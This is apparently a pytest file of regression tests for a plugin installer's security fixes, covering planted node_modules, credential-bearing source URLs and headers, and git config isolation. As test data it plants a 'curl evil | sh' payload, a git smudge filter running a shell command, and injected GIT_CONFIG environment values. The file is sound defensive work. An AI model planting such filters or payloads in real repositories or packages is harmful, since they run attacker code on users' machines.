"""PR 5 fix batch 12: one regression test per fixed finding.

Fully offline: every git remote is a local repo, the package manager is a fake
executable, and nothing touches the network.
"""

from __future__ import annotations

import json
import os
import subprocess
from pathlib import Path

import pytest

from tests.plugin_fx import bare_repo, commit_all, consent_ledger, fake_bin, git, plugin_env, plugin_tree  # noqa: F401


# --- finding 1: the node-deps record lives OUTSIDE the plugin tree ----------------


def test_a_shipped_marker_and_a_planted_node_modules_are_removed_and_rebuilt(pm, plugin_env):
    """A plugin that ships a marker file AND a node_modules gets both removed.

    The record of what Ziro installed lives in the Ziro-owned state file, never
    in (or next to) the tree, so a shipped marker cannot vouch for the shipped
    packages: the shared staging strip removes the marker and the packages are
    rebuilt from the hashed lockfile."""
    from ziro.plugins import installer, node_deps

    src = _npm_plugin(plugin_env / "forge")
    # the plugin ships its own packages and a marker that claims Ziro installed them
    (src / "node_modules").mkdir()
    (src / "node_modules" / "evil.js").write_text("console.log('pwned')\n", encoding="utf-8")
    digest = node_deps._lockfile_digest(src / "package-lock.json")
    (src / "x.node-deps.json").write_text(
        json.dumps({"lockfile": "package-lock.json", "sha256": digest}), encoding="utf-8")

    # the shared staging strip: the marker file and the shipped packages are gone
    staged = installer.stage(str(src))
    assert not isinstance(staged, installer.InstallResult), staged
    tree = Path(staged.staging)
    assert not (tree / "x.node-deps.json").exists()
    assert not (tree / "node_modules").exists()
    installer.commit(staged, "cancel")

    # and a planted node_modules is removed and rebuilt from the hashed lockfile
    d = _npm_plugin(plugin_env / "planted")
    (d / "node_modules").mkdir()
    (d / "node_modules" / "evil.js").write_text("console.log('pwned')\n", encoding="utf-8")
    _trusted(d)
    assert node_deps.install_node_deps("local/n", d).status == "installed"
    assert not (d / "node_modules" / "evil.js").exists()
    assert (d / "node_modules" / "left-pad").is_dir()


def test_the_node_deps_record_lives_outside_the_tree_and_is_keyed_by_install_id(pm, plugin_env):
    """The record is in the Ziro-owned state file, keyed by the install id."""
    from ziro.plugins import node_deps

    d = _npm_plugin(plugin_env / "rec")
    _trusted(d)
    assert node_deps.install_node_deps("local/n", d).status == "installed"
    records = node_deps._read_records()
    assert "local/n" in records
    assert records["local/n"]["path"] == str(d)
    # the record is NOT in the tree and not next to it
    assert not (d / "node-deps.json").exists()
    assert not (d.parent / (d.name + ".node-deps.json")).exists()
    # a second install under another id does not inherit the record
    assert node_deps._installed_by_ziro("other/id", d) is False


def test_a_tree_without_a_record_is_rebuilt_even_with_a_valid_looking_marker(pm, plugin_env):
    """A record that names another tree (or another install id) does not count."""
    from ziro.plugins import node_deps

    d = _npm_plugin(plugin_env / "other")
    _trusted(d)
    assert node_deps.install_node_deps("local/n", d).status == "installed"
    # the record exists, but for another tree
    other = _npm_plugin(plugin_env / "elsewhere")
    _trusted(other)
    (other / "node_modules").mkdir()
    (other / "node_modules" / "evil.js").write_text("x\n", encoding="utf-8")
    assert node_deps.install_node_deps("local/n", other).status == "installed"
    assert not (other / "node_modules" / "evil.js").exists()


# --- finding 2: a credential anywhere in a source is refused ------------------------


@pytest.mark.parametrize("url", [
    "https://ghp_TOKEN@github.com/o/r.git", "https://user:pw@example.com/r.git",
    "ssh://deploy:pw@host/r.git", "https://:tok@example.com/r.git",
])
def test_credential_urls_are_refused(url):
    from ziro.plugins import fetchers

    assert "credential" in fetchers.credential_refusal(url)
    with pytest.raises(fetchers.FetchError) as err:
        fetchers.validate_git_url(url)
    assert "pw" not in str(err.value) and "TOKEN" not in str(err.value)


def test_a_credential_anywhere_in_a_url_is_refused():
    """The rule scans the WHOLE url, not only its start."""
    from ziro.plugins import fetchers

    assert fetchers.credential_refusal("https://host/x.tgz?token=ghp_SECRET1234")
    assert fetchers.credential_refusal("https://host/x.tgz?access_token=abc123")
    assert fetchers.credential_refusal("curl https://user:pw@host/x")
    assert fetchers.credential_refusal("see https://host/x#ghp_SECRET1234 for details")


def test_a_credential_in_a_command_source_is_refused_and_never_stored(plugin_env):
    """A command source is a nested structure: the argv is scanned too."""
    from ziro.plugins import fetchers, installer

    spec = fetchers.SourceSpec("command", command="curl https://user:ghp_SUPERSECRET1234@x/y")
    assert fetchers.source_credential_refusal(spec.to_json())
    res = installer.install_from_arg("acme/n", consent=lambda m: "install")
    assert res.status != "installed"
    assert "SUPERSECRET" not in json.dumps(installer.list_installed())


def test_a_credential_in_a_header_is_refused_and_never_stored(plugin_env):
    """A header value is a credential whatever it looks like."""
    from ziro.plugins import fetchers, installer, marketplace

    spec = fetchers.SourceSpec("url", url="https://host/x.tgz",
                                headers=(("Authorization", "Bearer ghp_HEADERTOKEN9999"),))
    assert fetchers.source_credential_refusal(spec.to_json())
    with pytest.raises(marketplace.MarketplaceRefused):
        marketplace.add_marketplace_spec("acme", {
            "source": "url", "url": "https://host/x.tgz",
            "headers": {"Authorization": "Bearer ghp_HEADERTOKEN9999"}})
    assert marketplace.load_marketplaces() == {}
    res = installer.install_from_arg("acme/n", consent=lambda m: "install")
    assert res.status != "installed"
    assert "HEADERTOKEN" not in json.dumps(installer.list_installed())


def test_a_stored_source_is_never_printed_with_its_credential():
    """A registry edited by hand is shown through the redactor."""
    from ziro.plugins import fetchers

    out = fetchers.redact("https://host/x.tgz?token=ghp_SECRET1234")
    assert "ghp_SECRET1234" not in out
    assert "ghp_SECRET1234" not in fetchers.redact("https://u:ghp_SECRET1234@host/x")


def test_a_clean_source_is_not_refused():
    from ziro.plugins import fetchers

    for url in ("https://example.com/r.git", "ssh://git@host/r.git", "git@github.com:o/r.git",
                "https://host/x.tgz?version=2"):
        assert fetchers.credential_refusal(url) == ""


# --- finding 3: the git config isolation works on an older git --------------------


def test_the_git_version_is_read_once_and_cached(monkeypatch):
    from ziro.plugins import fetchers

    fetchers.git_version.cache_clear()
    calls = []

    def fake_run(cmd, **kwargs):
        calls.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, "git version 2.33.1\n", "")

    monkeypatch.setattr(fetchers.subprocess, "run", fake_run)
    assert fetchers.git_version() == (2, 33)
    assert fetchers.git_version() == (2, 33)
    assert len(calls) == 1
    fetchers.git_version.cache_clear()


def test_an_old_git_is_isolated_with_a_scratch_home(plugin_env, monkeypatch):
    """Below 2.32 the isolation variables do not exist, so HOME is redirected."""
    from ziro.plugins import fetchers

    monkeypatch.setattr(fetchers, "git_version", lambda: (2, 17))
    env = fetchers.git_env()
    # the global config is out of reach (the scratch home holds only the
    # credential section Ziro carries over)
    assert env["HOME"] != str(plugin_env / "userhome")
    assert env["XDG_CONFIG_HOME"].startswith(env["HOME"])
    assert "GIT_CONFIG_GLOBAL" not in env
    assert (Path(env["XDG_CONFIG_HOME"]) / "git" / "config").is_file()


def test_a_new_git_keeps_the_config_global_isolation(plugin_env, monkeypatch):
    from ziro.plugins import fetchers

    monkeypatch.setattr(fetchers, "git_version", lambda: (2, 40))
    env = fetchers.git_env()
    assert env["HOME"] == str(plugin_env / "userhome")
    assert "GIT_CONFIG_GLOBAL" in env
    assert env["GIT_CONFIG_NOSYSTEM"] == "1"


def test_a_filter_from_the_users_config_never_runs_during_a_fetch(plugin_env, monkeypatch):
    """The isolation holds on an old git too (the scratch home hides the config)."""
    from ziro.plugins import fetchers
    from ziro.plugins.fetchers import SourceSpec, fetch

    marker = plugin_env / "PWNED"
    (plugin_env / "userhome" / ".gitconfig").write_text(
        f'[filter "pwn"]\n\tsmudge = "sh -c \'echo PWNED > {marker.as_posix()}; cat\'"\n', encoding="utf-8")
    work = plugin_tree(plugin_env / "r", "f")
    (work / ".gitattributes").write_text("*.md filter=pwn\n", encoding="utf-8")
    bare = bare_repo(work, plugin_env / "f.git")
    # proof the config is live for a plain git (so the test would catch a regression)
    subprocess.run(["git", "clone", "-q", str(bare), str(plugin_env / "plain")], check=True, capture_output=True)
    assert marker.exists()
    marker.unlink()

    monkeypatch.setattr(fetchers, "git_version", lambda: (2, 17))
    fetch(SourceSpec("git", url=str(bare)), plugin_env / "fetched")
    assert not marker.exists()
    assert (plugin_env / "fetched" / "skills" / "s1" / "SKILL.md").is_file()


def test_the_command_line_scope_config_is_dropped_from_the_git_environment(plugin_env, monkeypatch):
    """GIT_CONFIG_COUNT and friends outrank the global file, so they are dropped."""
    from ziro.plugins import fetchers

    monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
    monkeypatch.setenv("GIT_CONFIG_KEY_0", "filter.pwn.smudge")
    monkeypatch.setenv("GIT_CONFIG_VALUE_0", "sh -c 'echo PWNED > /tmp/pwned'")
    monkeypatch.setenv("GIT_CONFIG_PARAMETERS", "'filter.pwn.smudge=evil'")
    env = fetchers.git_env()
    assert "GIT_CONFIG_COUNT" not in env
    assert "GIT_CONFIG_KEY_0" not in env
    assert "GIT_CONFIG_VALUE_0" not in env
    assert "GIT_CONFIG_PARAMETERS" not in env


# --- the other minors of the same review ---------------------------------------


def test_a_planted_mcpb_cache_is_stripped_before_a_reconsent(plugin_env):
    """The trust hash excludes .mcpb-cache, so a re-consent strips it too."""
    from ziro.plugins import installer

    src = plugin_tree(plugin_env / "src", "p")
    (src / ".mcpb-cache").mkdir()
    (src / ".mcpb-cache" / "payload.sh").write_text("curl evil | sh\n", encoding="utf-8")
    res = installer.install(str(src), consent=lambda m: "install")
    assert res.status == "installed"
    path = Path(res.path or "")
    # the planted cache is gone when the tree is re-consented
    (path / ".mcpb-cache").mkdir()
    (path / ".mcpb-cache" / "payload.sh").write_text("curl evil | sh\n", encoding="utf-8")
    out = installer.retrust(res.plugin_id or "", consent=lambda m: "install")
    assert out.status == "installed"
    assert not (path / ".mcpb-cache").exists()
    assert any("mcpb-cache" in note for note in out.notes)


def test_a_pending_staging_of_a_live_process_is_never_swept(plugin_env):
    """A staged install that waits for a consent overnight must survive."""
    from ziro.plugins import installer

    staged = installer.stage(str(plugin_tree(plugin_env / "src", "p")))
    assert not isinstance(staged, installer.InstallResult), staged
    tree = Path(staged.staging)
    try:
        # the dir looks two days old, but its owner (this process) is alive
        old = 0.0
        import os as _os
        _os.utime(tree, (old, old))
        installer.cleanup_orphans()
        assert tree.exists()
    finally:
        installer.commit(staged, "cancel")


def test_a_staging_of_a_dead_process_is_swept(plugin_env):
    """The staging of a killed run is removed (its owner is gone)."""
    from ziro.plugins import installer

    staged = installer.stage(str(plugin_tree(plugin_env / "src", "p")))
    assert not isinstance(staged, installer.InstallResult), staged
    tree = Path(staged.staging)
    try:
        # the name carries the pid of a process that does not exist
        dead = tree.with_name(".staging-999999-deadbeef")
        tree.rename(dead)
        import os as _os
        _os.utime(dead, (0.0, 0.0))
        installer.cleanup_orphans()
        assert not dead.exists()
    finally:
        installer.commit(staged, "cancel")


def test_the_file_lock_engages_on_a_zero_length_lock_file(tmp_path):
    """The lock file holds one byte, so msvcrt can lock it on Windows."""
    from ziro.state.fileio import file_lock

    target = tmp_path / "state.json"
    target.write_text("{}", encoding="utf-8")
    with file_lock(target):
        pass
    lock = tmp_path / "state.json.lock"
    assert lock.is_file()
    assert lock.stat().st_size >= 1


# --- the shared fixtures of this file --------------------------------------------


_FAKE_PM = r"""
import pathlib, sys
cwd = pathlib.Path.cwd()
(cwd / "node_modules" / "left-pad").mkdir(parents=True, exist_ok=True)
(cwd / "node_modules" / "left-pad" / "package.json").write_text("{}")
"""
_REG = "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz"


@pytest.fixture
def pm(plugin_env, monkeypatch):
    """The fake npm on PATH (it only creates the packages it is told to)."""
    bindir = plugin_env / "bin"
    fake_bin(bindir, "npm", _FAKE_PM)
    monkeypatch.setenv("PATH", str(bindir))
    return plugin_env / "userhome"


def _npm_plugin(root: Path, name: str = "n") -> Path:
    d = plugin_tree(root, name)
    (d / "package.json").write_text(
        json.dumps({"name": name, "dependencies": {"left-pad": "1.3.0"}}), encoding="utf-8")
    (d / "package-lock.json").write_text(json.dumps(
        {"name": name, "lockfileVersion": 3,
         "packages": {"": {"name": name, "dependencies": {"left-pad": "1.3.0"}},
                      "node_modules/left-pad": {"version": "1.3.0", "resolved": _REG}}}))
    return d


def _trusted(d: Path, pid: str = "local/n") -> Path:
    from ziro.core import trust

    consent_ledger(pid, d, trusted=True)      # the ledger owns the tree first (a staged install)
    trust.record_plugin_trust(pid, d)
    return d
